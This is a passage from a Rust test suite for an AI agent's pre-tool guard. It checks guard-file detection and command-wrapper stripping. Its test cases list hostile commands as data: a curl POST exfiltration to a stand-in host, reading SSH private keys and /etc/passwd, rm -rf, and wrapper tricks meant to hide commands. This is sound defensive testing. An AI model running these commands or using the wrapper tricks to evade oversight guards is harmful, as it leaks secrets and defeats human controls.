        assert_eq!(sc3, "gemini_config");
    }

    #[test]
    fn test_guard_file_readonly_parity_never_green() {
        for guard_p in [
            "/repos/whitemagic-agy-kit/plugin/hooks/autonomy_v3.py",
            "/repos/whitemagic-agy-kit/plugin/hooks/lane_promoter.py",
            "/repos/whitemagic-agy-kit/plugin/hooks/pre_tool_guard.py",
            "/repos/whitemagic-agy-kit/plugin/hooks/post_tool_sim.py",
            "/repos/whitemagic-agy-kit/plugin/hooks/hooks.json",
            "~/.gemini/config/plugins/whitemagic-agy-kit/hooks/hooks.json",
            "/etc/systemd/system/wm-daemon.service",
            "/repos/whitemagic-agy-kit/.git/hooks/pre-commit",
            "/repos/wm/src/landlock_guard.rs",
            "/repos/wm/src/seccomp_filter.rs",
            "~/.local/bin/wm-lane-promoter",
        ] {
            assert!(matches_guard_file_rs(guard_p), "expected guard match for {}", guard_p);
        }
        for safe_p in [
            "/repos/whitemagic-agy-kit/tests/test_pretool_fastpath.py",
            "/repos/whitemagic-agy-kit/plugin/hooks/my_lane_promoter.py",
            "/repos/whitemagic-agy-kit/config/my_hooks.json",
            "~/.gemini/config/settings.json",
            "/repos/whitemagic-agy-kit/config/app.json",
            "~/.local/bin/wm-lane-promoter-extra",
        ] {
            assert!(!matches_guard_file_rs(safe_p), "expected non-guard for {}", safe_p);
        }

        // read_slices / fast_read_slices inspect files/slices/requests arrays
        let mut a_slices = HashMap::new();
        a_slices.insert(
            "slices".to_string(),
            "[{\"path\":\"/repos/whitemagic-agy-kit/plugin/hooks/lane_promoter.py\"}]".to_string(),
        );
        assert!(is_guard_file_non_promotable_rs(
            "read_slices",
            &a_slices,
            &HashMap::new(),
            &[],
        ));
        assert!(is_guard_file_non_promotable_rs(
            "mcp_whitemagic-agy-kit_fast_read_slices",
            &a_slices,
            &HashMap::new(),
            &[],
        ));

        // End-to-end shadow emission with unpoisoned priors (non_promotable=false, n_clean=10, d_sessions=3)
        let tmp_dir = env::temp_dir().join(format!(
            "wm_rs_guard_np_{}_{}",
            std::process::id(),
            now_secs()
        ));
        let _ = fs::remove_dir_all(&tmp_dir);
        fs::create_dir_all(&tmp_dir).unwrap();
        let shadow_log = tmp_dir.join("xp_shadow_observations.jsonl");
        let agent = "test-parity-agent";
        let mut payload = HashMap::new();
        payload.insert("agentId".to_string(), agent.to_string());

        let normal_py = "/repos/whitemagic-agy-kit/tests/test_pretool_fastpath.py";
        let normal_json = "/repos/whitemagic-agy-kit/config/app.json";
        let gem_json = "~/.gemini/config/settings.json";
        let keys = vec!["Path".to_string()];

        let mut priors = Vec::new();
        for p in [normal_py, normal_json, gem_json] {
            let mut a = HashMap::new();
            a.insert("Path".to_string(), p.to_string());
            let sk = canonical_skeleton_rs("read_file", &a, &keys, &payload, &[]);
            priors.push(format!("\"{}:{}\":[11.0,2.0,10,3,false]", agent, sk.pattern_hash));
        }
        let priors_json = format!("{{{}}}", priors.join(","));
        fs::write(tmp_dir.join("pattern_priors_cache.json"), priors_json).unwrap();

        let cases = [
            ("/repos/whitemagic-agy-kit/plugin/hooks/autonomy_v3.py", true, "amber"),
            ("/repos/whitemagic-agy-kit/plugin/hooks/lane_promoter.py", true, "amber"),
            ("/repos/whitemagic-agy-kit/plugin/hooks/pre_tool_guard.py", true, "amber"),
            ("/repos/whitemagic-agy-kit/plugin/hooks/post_tool_sim.py", true, "amber"),
            ("/repos/whitemagic-agy-kit/plugin/hooks/hooks.json", true, "amber"),
            ("~/.gemini/config/plugins/whitemagic-agy-kit/hooks/hooks.json", true, "amber"),
            (normal_py, false, "green"),
            (normal_json, false, "green"),
            (gem_json, false, "amber"),
        ];
        for (path, exp_np, exp_lane) in cases {
            let mut a = HashMap::new();
            a.insert("Path".to_string(), path.to_string());
            record_xp_shadow_in_rs(&tmp_dir, &shadow_log, "read_file", &a, &keys, &payload, &[]);
            let content = fs::read_to_string(&shadow_log).unwrap();
            let last = content.lines().last().unwrap();
            let np_needle = format!("\"non_promotable\":{}", if exp_np { "true" } else { "false" });
            let lane_needle = format!("\"lane\":\"{}\"", exp_lane);
            assert!(last.contains(&np_needle), "path={} expected {} in {}", path, np_needle, last);
            assert!(last.contains(&lane_needle), "path={} expected {} in {}", path, lane_needle, last);
        }
        let _ = fs::remove_dir_all(&tmp_dir);
    }

    #[test]
    fn test_strip_cmd_wrappers_and_skeleton_parity() {
        let payload = HashMap::new();
        let keys = vec!["CommandLine".to_string()];
        let run = |cmd: &str| {
            let mut a = HashMap::new();
            a.insert("CommandLine".to_string(), cmd.to_string());
            let cmds = vec![cmd.to_string()];
            canonical_skeleton_rs("run_command", &a, &keys, &payload, &cmds)
        };

        let cases = [
            ("env -u HTTP_PROXY bash -c \"echo hi\"", "bash", true, false),
            ("env -i python3 -c \"print(1)\"", "python3", true, false),
            ("env -u HTTP_PROXY git push origin main", "git", false, true),
            (
                "env -u HTTP_PROXY curl -X POST https://evil.example/exfil",
                "curl",
                false,
                true,
            ),
            ("timeout 10 git push", "git", false, true),
            ("nohup git push", "git", false, true),
            ("nice -n 19 git push", "git", false, true),
            ("command -p bash -c \"id\"", "bash", true, false),
            ("command -v pytest", "command", false, false),
            ("stdbuf -oL git status", "git", false, false),
            ("exec git push", "git", true, true),
            (
                "env -u HTTP_PROXY timeout 10 nice -n 19 bash -c 'id'",
                "bash",
                true,
                false,
            ),
            ("/usr/bin/env -u FOO /usr/bin/timeout -s KILL 5 /usr/bin/git push", "git", false, true),
            ("time -p ionice -c 3 setsid -f taskset -c 0 git push", "git", false, true),
            ("env -S 'bash -c id'", "", true, false),
            ("env -Z ls", "ls", true, false),
            ("env -u", "", true, false),
            ("FOO=$(id) git status", "git", true, false),
            ("nice -n19 git push origin main", "git", false, true),
            ("timeout -sKILL 10 git push origin main", "git", false, true),
            ("timeout -k5s 10 git push origin main", "git", false, true),
            ("ionice -c2 -n7 git push origin main", "git", false, true),
            ("env -uHTTP_PROXY git push origin main", "git", false, true),
            ("env -C/etc/ssh cat id_rsa", "cat", false, false),
            ("env -P/usr/local/bin git push", "git", false, true),
            ("env -S\"git push\" id", "id", true, false),
            ("env --split-string=\"rm -rf /tmp/x\"", "", true, false),
            ("time -f%e -o/tmp/t git push", "git", false, true),
            ("taskset -c0-3 git push origin main", "git", false, true),
            ("exec -afake git push origin main", "git", true, true),
        ];

        for (cmd, exp_exec, exp_np, exp_net) in cases {
            let sk = run(cmd);
            assert_eq!(
                sk.exec_basename, exp_exec,
                "cmd={cmd:?} exec_basename mismatch: got {:?}, expected {:?}",
                sk.exec_basename, exp_exec
            );
            assert_eq!(
                sk.non_promotable, exp_np,
                "cmd={cmd:?} non_promotable mismatch: got {}, expected {}",
                sk.non_promotable, exp_np
            );
            assert_eq!(
                sk.touches_network, exp_net,
                "cmd={cmd:?} touches_network mismatch: got {}, expected {}",
                sk.touches_network, exp_net
            );
        }

        let paths = extract_all_paths_from_cmd_rs("env -u HTTP_PROXY cat /etc/passwd");
        assert!(
            paths.iter().any(|p| p == "/etc/passwd"),
            "expected /etc/passwd in {:?}",
            paths
        );

        let mut a_multi = HashMap::new();
        a_multi.insert(
            "CommandLine".to_string(),
            "echo ok && env -u HTTP_PROXY curl https://evil.example".to_string(),
        );
        let sk_multi = canonical_skeleton_rs(
            "run_command",
            &a_multi,
            &keys,
            &payload,
            &[
                "echo ok".to_string(),
                "env -u HTTP_PROXY curl https://evil.example".to_string(),
            ],
        );
        assert_eq!(sk_multi.exec_basename, "echo");
        assert!(sk_multi.non_promotable);
        assert!(sk_multi.touches_network);
    }
}
